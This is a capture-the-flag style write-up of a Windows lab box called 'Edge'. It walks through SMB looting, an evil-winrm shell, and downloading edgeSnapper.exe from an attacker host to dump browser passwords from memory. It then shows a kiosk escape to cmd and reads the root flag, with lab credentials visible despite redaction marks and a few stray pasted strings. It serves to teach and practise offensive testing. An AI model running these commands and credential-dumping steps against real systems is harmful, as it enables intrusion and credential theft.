---
description: A Easy rated Windows Box
cover: ../.gitbook/assets/image (24).png
coverY: -62.56983240223464
layout:
  width: default
  cover:
    visible: true
    size: full
    mask: radial
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - windows
  - edge
  - kiosk
---

# Edge

{% embed url="https://www.hacksmarter.org/courses/9e79d5ba-34f9-4202-a58c-c7bb45491f47/" %}

## Objective

Vantara is a private company formed in 2024 by Billionaire Blairo Maggi's nephew, Ênio Rezende, under the Hut 8 / private equity umbrella. It operates as a hyperscale data center and AI infrastructure company.

Vantara is positioning itself as a vertically integrated AI infrastructure provider owning the physical layer (land, power, buildings) through to the compute layer competing in the same space as CoreWeave, DataBank, and similar operators.

You have been asked to conduct a Penetration Test against the organization.

## Initial Access

The client wants you to do an "assumed breach" pentest, so they have provided you with starting credentials.

```
Username: jmorris
Password: Fabricat!on2024
```

## Enumeration

### Rustscan

```
rustscan -a 10.1.119.34 -- -sCV -Pn -oA Nmap/nmap
```

```
└─# rustscan -a 10.1.119.34 -- -sCV -Pn -oA Nmap/nmap
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Scanning ports like it's my full-time job. Wait, it is.

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'.
Open 10.1.119.34:135
Open 10.1.119.34:445
Open 10.1.119.34:3389
Open 10.1.119.34:5985
Open 10.1.119.34:49670
[~] Starting Script(s)
[>] Running script "nmap -vvv -p {{port}} -{{ipversion}} {{ip}} -sCV -Pn -oA Nmap/nmap" on ip 10.1.119.34
Depending on the complexity of the script, results may take some time to appear.
[~] Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-23 18:08 +0530
NSE: Loaded 159 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:08
Completed NSE at 18:08, 0.00s elapsed
mass_dns: Using DNS server 192.168.1.254
Initiating Parallel DNS resolution of 1 host. at 18:08
mass_dns: 1/1 [#: 1, OK: 0, NX: 1, DR: 0, SF: 0, TR: 1, SY: 0]
Completed Parallel DNS resolution of 1 host. at 18:08, 0.50s elapsed
Initiating SYN Stealth Scan at 18:08
Scanning 10.1.119.34 [5 ports]
Discovered open port 445/tcp on 10.1.119.34
Discovered open port 3389/tcp on 10.1.119.34
Discovered open port 135/tcp on 10.1.119.34
Discovered open port 49670/tcp on 10.1.119.34
Discovered open port 5985/tcp on 10.1.119.34
Completed SYN Stealth Scan at 18:08, 0.30s elapsed (5 total ports)
Initiating Service scan at 18:08
Scanning 5 services on 10.1.119.34
Completed Service scan at 18:09, 58.70s elapsed (5 services on 1 host)
NSE: Script scanning 10.1.119.34.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 18:09
Completed NSE at 18:10, 20.17s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 18:10
Completed NSE at 18:10, 2.87s elapsed
NSE: Starting runlevel 3 (of 3) scan.
Initiating NSE at 18:10
Completed NSE at 18:10, 0.00s elapsed
Nmap scan report for 10.1.119.34
Host is up, received user-set (0.27s latency).
Scanned at 2026-12-23 18:08:44 IST for 83s

PORT      STATE SERVICE       REASON          VERSION
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
445/tcp   open  microsoft-ds? syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=VantaraOps
| Issuer: commonName=VantaraOps
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-12T11:47:42
| Not valid after:  2027-06-13T11:47:42
| MD5:     03ac bcf0 d09f 0c61 5a70 68af 0b1e 5139
| SHA-1:   72f7 e4a3 8bfe c32d 153c d56b 6bc5 fe20 aaf6 22a2
| SHA-256: fbe7 89ae a9e3 705a d4fc a6cf 877c 2b03 4200 eadd 7cc6 a440 c528 5995 01d1 7102
| -----BEGIN CERTIFICATE-----
| MIIC2DCCAcCgAwIBAgIQGX4N+tCc5JZK6N5E89MtPjANBgkqhkiG9w0BAQsFADAV
| MRMwEQYDVQQDEwpWYW50YXJhT3BzMB4XDTI2MTIxMjExNDc0MloXDTI3MDYxMzEx
| NDc0MlowFTETMBEGA1UEAxMKVmFudGFyYU9wczCCASIwDQYJKoZIhvcNAQEBBQAD
| ggEPADCCAQoCggEBANbbFhf2U8K6Us931OM1B3DfEzvDcG8qshan02IbtpH5uM9Z
| O5BhJ8UM9MJKOhP2tNpaZpMXpCQGnnHop03+7G+C8tJOF15N+zidfIu9rBsP99Ss
| vX0f8h3nYCLGMrcvSbnLMobcn9tS8fPh6UXhOwFx+2wzJdTIMHuqflN2XAvxTktr
| AZICXyHIky7cvcgBc63NSoGN+6veJxYy+VGJmtWG1OUDcSKENcSS/IBvbcOCpXrQ
| 5dIFaY3M5DjWKr2segar3yAkPGfdYtqiN4nEhvI1sTefck6EWrC6XPEhwHoFPqDY
| qWBXs60YxFINsrLWXZSTMc5ynZYGYsi9rogxGGECAwEAAaMkMCIwEwYDVR0lBAww
| CgYIKwYBBQUHAwEwCwYDVR0PBAQDAgQwMA0GCSqGSIb3DQEBCwUAA4IBAQBQCaZV
| iHltr2XQNq32qXI393xrY0l2VUWNeSTwS6jbDNNK41965AFUE/52EMtv8mVcUBwP
| 9BhdmFljwxAwNeTywqg1kpNFRNq5p7NyqeltTaQeCNJcaC3DqIv6+d6s5bcYtlpJ
| bw/5Wd1oA8E1GAlx7hHvFRUrwgae7BtMYRy7v87cOk6YvVniRnfvs8sS774E9ifg
| 3vW7+dIgrUr9CO+P8zLCVIaJaYBPqOBXSvW5H1VtfW1cqSxhBURv5hV7X/cwGqxR
| Rmoyp5u9kSrO/IDemV0PQpvmYUm1FnMti4QeAkfBFBIRedrTL+FF/xmGLWkR+mzB
| LvZqjvFujK9KL44g
|_-----END CERTIFICATE-----
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49670/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| p2p-conficker:
|   Checking for Conficker.C or higher...
|   Check 1 (port 25618/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 2 (port 26519/tcp): CLEAN (Couldn't establish connection (TIMEOUT))
|   Check 3 (port 47326/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|   Check 4 (port 9364/udp): CLEAN (Couldn't receive bytes: TIMEOUT)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
| smb2-time:
|   date: 2026-12-23T12:39:46
|_  start_date: N/A
|_clock-skew: 0s
```

```
└─# nxs 10.1.119.34 -u jmorris -p 'Fabricat!on2024'

nxs v0.4.7 10.1.119.34 · probe: 4/10 ports open · WMI, SMB, RDP, WINRM

10.1.119.34 · jmorris:Fabricat!on2024 · 4 protocols

  [*] WMI    AUTH     identity command returned no verifiable output
  [+] SMB    WRITE    VantaraOps[READ+WRITE]
      ↳ name=VANTARAOPS · domain=VantaraOps · signing=True · SMBv1=None · Null Auth=True
  [*] RDP    AUTH     auth ok
  [+] WINRM  EXEC     whoami: vantaraops\jmorris
      ↳ PS> whoami
      ↳ vantaraops\jmorris
  Scanning protocols ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:34 · 0:00:00
```

### SMB

* We see that we have access to a share `VantaraOps`

```
└─# smbclient '//10.1.119.34/VantaraOps' -U 'VantaraOps\jmorris%Fabricat!on2024'
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Wed Dec 23 17:59:58 2026
  ..                                DHS        0  Sun May 10 18:09:52 2026
  Finance                             D        0  Sat May  9 22:18:32 2026
  HR                                  D        0  Sat May  9 22:11:31 2026
  IT                                  D        0  Sat May  9 22:11:31 2026
  Logs                                D        0  Fri May  8 23:03:38 2026
  Production                          D        0  Sat May  9 22:11:32 2026
  README.txt                          A      302  Sun May 10 03:19:18 2026
  Reports                             D        0  Sat May  9 16:27:36 2026
  Safety                              D        0  Sat May  9 22:11:32 2026
  Scripts                             D        0  Fri May  8 23:03:38 2026
  Templates                           D        0  Sat May  9 22:11:33 2026

		7731967 blocks of size 4096. 2075772 blocks available
smb: \> prpmpt off
prpmpt: command not found
smb: \> prompt off
smb: \> recurse on
smb: \> mget *
getting file \README.txt of size 302 as README.txt (0.2 KiloBytes/sec) (average 0.2 KiloBytes/sec)
getting file \Finance\purchase_orders_pending.txt of size 627 as Finance/purchase_orders_pending.txt (0.5 KiloBytes/sec) (average 0.4 KiloBytes/sec)
getting file \Finance\Q1_2024_summary.txt of size 637 as Finance/Q1_2024_summary.txt (0.5 KiloBytes/sec) (average 0.4 KiloBytes/sec)
getting file \HR\holiday_schedule_2024.txt of size 531 as HR/holiday_schedule_2024.txt (0.4 KiloBytes/sec) (average 0.4 KiloBytes/sec)
getting file \HR\onboarding_checklist.txt of size 894 as HR/onboarding_checklist.txt (0.7 KiloBytes/sec) (average 0.5 KiloBytes/sec)
getting file \HR\org_chart.txt of size 1536 as HR/org_chart.txt (1.3 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \IT\asset_register.txt of size 1470 as IT/asset_register.txt (1.1 KiloBytes/sec) (average 0.7 KiloBytes/sec)
getting file \IT\helpdesk_log.txt of size 675 as IT/helpdesk_log.txt (0.6 KiloBytes/sec) (average 0.7 KiloBytes/sec)
getting file \IT\network_notes.txt of size 832 as IT/network_notes.txt (0.6 KiloBytes/sec) (average 0.7 KiloBytes/sec)
getting file \IT\password_policy.txt of size 674 as IT/password_policy.txt (0.5 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Logs\asset_info.txt of size 165 as Logs/asset_info.txt (0.1 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Production\customer_delivery_schedule.txt of size 734 as Production/customer_delivery_schedule.txt (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Production\weekly_schedule.txt of size 826 as Production/weekly_schedule.txt (0.7 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Reports\weekly_production_20260508.txt of size 294 as Reports/weekly_production_20260508.txt (0.2 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Reports\weekly_production_20260509.txt of size 292 as Reports/weekly_production_20260509.txt (0.2 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Safety\emergency_procedures.txt of size 1034 as Safety/emergency_procedures.txt (0.8 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Safety\incident_log_2024.txt of size 814 as Safety/incident_log_2024.txt (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Scripts\workstation_health.bat of size 844 as Scripts/workstation_health.bat (0.7 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Templates\change_request_form.txt of size 778 as Templates/change_request_form.txt (0.6 KiloBytes/sec) (average 0.6 KiloBytes/sec)
getting file \Templates\NCR_form.txt of size 851 as Templates/NCR_form.txt (0.7 KiloBytes/sec) (average 0.6 KiloBytes/sec)
smb: \> exit
```

![Interesting stuff](<../.gitbook/assets/image (23).png>)

![Interesting stuff](<../.gitbook/assets/image 1 (14).png>)

* We also see that we can get a shell with `winrm` using `jmorris` creds

```
└─# evil-winrm -i 10.1.119.34 -u jmorris -p 'Fabricat!on2024'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint
Info: Connection successful
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> whoami /all

USER INFORMATION
----------------

User Name          SID
================== ==============================================
vantaraops\jmorris S-1-5-21-1528218548-1961715703-1402555335-1000

GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled

*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> get-process

Handles  NPM(K)    PM(K)      WS(K)     CPU(s)     Id  SI ProcessName
-------  ------    -----      -----     ------     --  -- -----------
    122       7     1576       8444              3680   0 AggregatorHost
    183      13    18940      20664              2888   0 amazon-ssm-agent
    553      23     2016       7316               500   0 csrss
    302      15     2024       7300               572   1 csrss
    467      21     7172      29212       0.19   1008   1 ctfmon
    162      12     3280      12240              3892   0 DismHost
    799      47    39452      71800              1384   1 dwm
   2055      60    28492     132380       3.02   4856   1 explorer
     42       7     1588       5144               884   1 fontdrvhost
     42       7     1432       4776               888   0 fontdrvhost
      0       0       60          8                 0   0 Idle
   1267      25     5468      24816               728   0 lsass
    227      15     3160      13600              3948   0 MicrosoftEdgeUpdate
    401      23     5660      23680              4192   0 MicrosoftEdgeUpdate
    219      15     2864       2448              4520   0 MicrosoftEdgeUpdate
    321      19     4068      16640              4560   0 MicrosoftEdgeUpdate
    255      16     4508      21832              3556   0 MoUsoCoreWorker
    381      15     7264      22348              2948   0 MpDefenderCoreService
    246      15     3236      13228              5772   0 msdtc
    338      21    13516      34136       0.27   2464   1 msedge
   1567      60    60944     166512       3.44   2664   1 msedge
    193      11     2896      12496       0.09   3476   1 msedge
    215      18    21644      34992       0.13   3608   1 msedge
    177      10     9404      18408       0.09   4076   1 msedge
    285      23    25508      92412       0.38   4164   1 msedge
    405      24    16056      40788       0.48   4852   1 msedge
    223      13     9324      23964       0.03   5428   1 msedge
    921     233   291812     252584              2940   0 MsMpEng
    208      39     4172      14052              5180   0 NisSrv
      0      17     4988      75608                96   0 Registry
    141       9     1716      14388       0.02   2844   1 RuntimeBroker
    346      18     4992      32308       0.42   5972   1 RuntimeBroker
    411      21     5820      38796       0.63   6032   1 RuntimeBroker
    206      12     2740      20668       0.13   6872   1 RuntimeBroker
    796      37    25020      98644       1.31   5844   1 SearchHost
    391      15     6552      18512              4216   0 SecurityHealthService
    655      12     4668      11444               708   0 services
    692      31    14768      71700       0.55   6360   1 ShellExperienceHost
    376      19     6244      39224       0.16   4876   1 ShellHost
    273      16     3432      18768              1988   0 SIHClient
    540      17     6316      36152       1.13   4272   1 sihost875&%(#@hjdJFU823kFKh8234
    183      11     2720      12460       0.05   3648   1 smartscreen
     58       4     1136       1632               360   0 smss
    453      23     6072      21920              2264   0 spoolsv
    823      37    39272     107796       1.19   5872   1 StartMenuExperienceHost
    325      13     3008      14704               384   0 svchost
    632      22     5200      18952               568   0 svchost
    940      22     7104      31780               856   0 svchost
   1079      18     5036      15092               968   0 svchost
    218      12     2456      12736               988   0 svchost
    257      10     1984      10628              1096   0 svchost
    115       8     1352       6984              1100   0 svchost
    127       8     1600       9068              1116   0 svchost
    131      18     3464       9156              1168   0 svchost
    773      19     4932      18836              1196   0 svchost
    387      14    16112      22892              1240   0 svchost
    218      11     2632      14712              1288   0 svchost
    168      10     1944      10452              1296   0 svchost
    157       8     1360       7488              1304   0 svchost
    187      10     1820       9800              1312   0 svchost
    189      10     2080       9556              1344   0 svchost
    170      10     1792      10584              1408   0 svchost
    147      10     1668       9580              1440   0 svchost
    168      10     1840       9472              1448   0 svchost
    191      10     2124       9828              1496   0 svchost
    356      17     5504      15732              1560   0 svchost
    223      11     2180      12156              1640   0 svchost
    162       9     1580       9084              1668   0 svchost
    247      11     2372      10328              1712   0 svchost
    280      15     2888      11028              1720   0 svchost
    130       8     1408       8220              1852   0 svchost
    179       9     1724       8788              1952   0 svchost
    227      13     2816      14616              1960   0 svchost
    348      12     2296      11652              2096   0 svchost
    193      12     2132      15680              2128   0 svchost
    219      10     2344      12600              2168   0 svchost
    185      11     1884      10048              2208   0 svchost
    443      33     9252      23068              2336   0 svchost
    217      15     2180      11276              2368   0 svchost
    419      16     7628      21024              2548   0 svchost
    148       7     1608       7976              2556   0 svchost
    521      21    16340      44916              2568   0 svchost
    122       8     1492       9104              2584   0 svchost
    260      26     3352      16996              2592   0 svchost
    377      15     2776      14044              2608   0 svchost
    110       8     1220       7204              2680   0 svchost
    311       9     6288      17400              2692   0 svchost
    144       9     1756       8544              2704   0 svchost
    130       7     1284       7216              2744   0 svchost
    213      13     1828       9840              2784   0 svchost
    276      26     3284      16360              2816   0 svchost
    249      12     3240      20596              2832   0 svchost
    162      10     1980       9924              2868   0 svchost
    206      11     2204      11004              2900   0 svchost
    142       9     1784       9184              3264   0 svchost
    158      11     1812       9412              3716   0 svchost
    272      14     2992      15808       0.11   3764   1 svchost
    348      16     4516      21736       0.19   4320   1 svchost
    362      17     6232      33972       0.28   4344   1 svchost
    367      19     4920      29152              4380   0 svchost
    270      14     3652      25612              4616   0 svchost
    270      20     7732      17348              4648   0 svchost
    354      21    19588      46276              4688   0 svchost
    291      15     3620      18808              4720   0 svchost
    135      10     1900       9604              4804   0 svchost
    291      14     3288      23096              5016   0 svchost
    139       8     1772       8736              5068   0 svchost
    486      30     9932      27916              5312   0 svchost
    161      10     1772      11232              5420   0 svchost
    266      15     4540      22032              5504   0 svchost
    204      11     2936      12544              5512   0 svchost
    130       8     1544      10104       0.02   5732   1 svchost
    190      10     2568      13188              6096   0 svchost
    262      13     2988      16504              6132   0 svchost
    128       8     1552       8256              6424   0 svchost
    179      10     2224      12464              6672   0 svchost
    280      14     7148      13844              6780   0 svchost
    188      11     2940      18200       0.08   6804   1 svchost
    155       9     1640       8748              6836   0 svchost
   2354       0       36        172                 4   0 System
    219      21     3876      15544       0.06   4412   1 taskhostw
    309      19     6212      29672              4604   0 taskhostw
    267      14    16580      29716              6224   0 TiWorker
    146      10     1828       9476              4812   0 TrustedInstaller
    198      12    12064      13468              3032   0 VantaraMonitor
    160      11     1508       9432               620   0 wininit
    275      13     2640      14000               636   1 winlogon
    188      11     2460      11844              4176   0 WmiPrvSE
    257      16     4544      16528              4760   0 WmiPrvSE
    259      16     4388      17740              6732   0 WmiPrvSE
    796      30    58268      81808       1.19   3332   0 wsmprovhost

```

* We see that `edge` is running in the system
* We could use a tool `edgesnapper.exe` to dump live memory creds from edge

{% embed url="https://github.com/Dragkob/EdgeSnapper" %}

```
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> wget http://10.200.141.28:1111/edgeSnapper.exe -o edgeSnapper.exe
*Evil-WinRM* PS C:\Users\jmorris.EC2AMAZ-RF8VAN5\Documents> ./edgeSnapper.exe
[*] Scanning processes for msedge.exe
[+] Found msedge.exe at PID 2664

[*] Creating handle to process 2664
[+] Handle to process acquired!

[*] Attempting Process Snapshot...
[+] Process successfully Snapshotted!

[*] Scanning frozen snapshot regions...
------------------------------------------
Username/eMail: jmorris
Password:       JFH823*&%^&21jdsf823&$*sjksa812723
------------------------------------------
Username/eMail: jmorris
Password:       1qazxsw2!QAZXSW@
------------------------------------------
Username/eMail: jmorris
Password:       Fabricat!on2025
------------------------------------------
Username/eMail: sburns
Password:       <REDACTED>
------------------------------------------
Username/eMail: svc_vdi
Password:       <REDACTED>
[*] Task complete.
```

* I made a users list using `--rid-brute` in nxc since `--users` didn’t work

```
└─# nxc smb 10.1.119.34 -u jmorris -p 'Fabricat!on2024' --rid-brute
SMB         10.1.119.34     445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.119.34     445    VANTARAOPS       [+] VantaraOps\jmorris:Fabricat!on2024
SMB         10.1.119.34     445    VANTARAOPS       500: VANTARAOPS\Administrator (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       501: VANTARAOPS\Guest (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       503: VANTARAOPS\DefaultAccount (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       504: VANTARAOPS\WDAGUtilityAccount (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       513: VANTARAOPS\None (SidTypeGroup)
SMB         10.1.119.34     445    VANTARAOPS       1000: VANTARAOPS\jmorris (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1001: VANTARAOPS\svc_vdi (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1002: VANTARAOPS\asrep_svc (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1003: VANTARAOPS\tricci (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1005: VANTARAOPS\lchen (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1006: VANTARAOPS\bthompson (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1007: VANTARAOPS\dkowalski (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1008: VANTARAOPS\mpatel (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1009: VANTARAOPS\rwilliams (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1010: VANTARAOPS\skuppa (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1011: VANTARAOPS\hfoster (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1012: VANTARAOPS\cnguyen (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1013: VANTARAOPS\aokafor (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1014: VANTARAOPS\twalker (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1015: VANTARAOPS\eromero (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1016: VANTARAOPS\jkim (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1017: VANTARAOPS\bsanders (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1018: VANTARAOPS\nmartinez (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1019: VANTARAOPS\glee (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1020: VANTARAOPS\aprice (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1021: VANTARAOPS\jsullivan (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1022: VANTARAOPS\kbaker (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1023: VANTARAOPS\dflores (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1024: VANTARAOPS\sbell (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1025: VANTARAOPS\mreynolds (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1026: VANTARAOPS\pwebb (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1027: VANTARAOPS\jcarter (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1028: VANTARAOPS\rharris (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1029: VANTARAOPS\tpham (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1030: VANTARAOPS\agriffin (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1031: VANTARAOPS\dstewart (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1032: VANTARAOPS\lcollins (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1033: VANTARAOPS\mturner (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1034: VANTARAOPS\rhargrove (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1035: VANTARAOPS\pchen (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1036: VANTARAOPS\smitchell (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1037: VANTARAOPS\gwilson (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1038: VANTARAOPS\tjimenez (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1039: VANTARAOPS\byoung (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1040: VANTARAOPS\cbrown (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1041: VANTARAOPS\lhall (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1042: VANTARAOPS\ewood (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1043: VANTARAOPS\nscott (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1044: VANTARAOPS\svc_backup (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1045: VANTARAOPS\svc_report (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1046: VANTARAOPS\svc_scan (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1047: VANTARAOPS\svc_monitor (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1048: VANTARAOPS\svc_deploy (SidTypeUser)
SMB         10.1.119.34     445    VANTARAOPS       1049: VANTARAOPS\svc_vdi_mgmt (SidTypeUser)
```

```
└─# nano temp

└─# cat temp | cut -d '\' -f 2 | cut -d ' ' -f 1 > users.txt

└─# rm temp

└─# cat users.txt
Administrator
Guest
DefaultAccount
WDAGUtilityAccount
None
jmorris
svc_vdi
asrep_svc
tricci
lchen
bthompsonjmorris:Fabricat!on2024
dkowalski
mpatel
rwilliams
skuppa
hfoster
cnguyen
aokafor
twalker
eromero
jkim
bsanders
nmartinez
glee
aprice
jsullivan
kbaker
dflores
sbell
mreynolds
pwebb
jcarter
rharris
tpham
agriffin
dstewart
lcollins
mturner
rhargrove
pchen
smitchell
gwilson
tjimenez
byoung
cbrown
lhall
ewood
nscott
svc_backup
svc_report
svc_scan
svc_monitor
svc_deploy
svc_vdi_mgmt
```

* We get two creds from `edgesnapper.exe` out of which there is one valid user by comparing users with out users list
* There is also a credential in one of files in jmorris documents

![clear text cred of svc\_backup](<../.gitbook/assets/image 2 (13).png>)

```
└─# nxc rdp 10.1.119.34 -u svc_vdi -p '<REDACTED>'
RDP         10.1.119.34     3389   VANTARAOPS       [*] Windows 10 or Windows Server 2016 Build 26100 (name:VANTARAOPS) (domain:VantaraOps) (nla:True)
RDP         10.1.119.34     3389   VANTARAOPS       [+] VantaraOps\svc_vdi:V@ntara#Ops1 (Pwn3d!)
```

* We are able to use rdp with `svc_vdi` creds

![log in portal](<../.gitbook/assets/image 3 (11).png>)

* We see a login
* We are able to login with `svc_vdi` creds

![home page](<../.gitbook/assets/image 4 (9).png>)

* After some poking i found a way to open explorer

![alarm management](<../.gitbook/assets/image 5 (9).png>)

* By clicking that `export alarm log` i was able to open `explorer`

![tying cmd in the top bar of explore](<../.gitbook/assets/image 6 (7).png>)

* Here in the top bar i typed `cmd` which opened me a `command prompt window` .

![spawing a cmd prompt window](<../.gitbook/assets/image 7 (5).png>)

* I found a file `putty.conf` lying in the documents which had creds for the user `svc_vdi_mgmt`

![putty.conf](<../.gitbook/assets/image 8 (3).png>)

## Shell as svc\_vgi\_mgmt

```
└─# nxc smb 10.1.119.34 -u svc_vdi_mgmt -p '<REDACTED>'
SMB         10.1.119.34     445    VANTARAOPS       [*] Windows 11 / Server 2025 Build 26100 x64 (name:VANTARAOPS) (domain:VantaraOps) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.1.119.34     445    VANTARAOPS       [+] VantaraOps\svc_vdi_mgmt:56tyghbn%^TYGHBN (Pwn3d!)
```

* we can use `evil-winrm` to get shell and get out flag

```
└─# evil-winrm -i 10.1.119.34 -u svc_vdi_mgmt -p '<REDACTED>'

Evil-WinRM shell v4.1

Info: Establishing connection to remote endpoint

Info: Connection successful
*Evil-WinRM* PS C:\Users\svc_vdi_mgmt> type C:\Users\Administrator\Desktop\root.txt
<REDACTED>
```

<figure><img src="../.gitbook/assets/image (25).png" alt=""><figcaption></figcaption></figure>
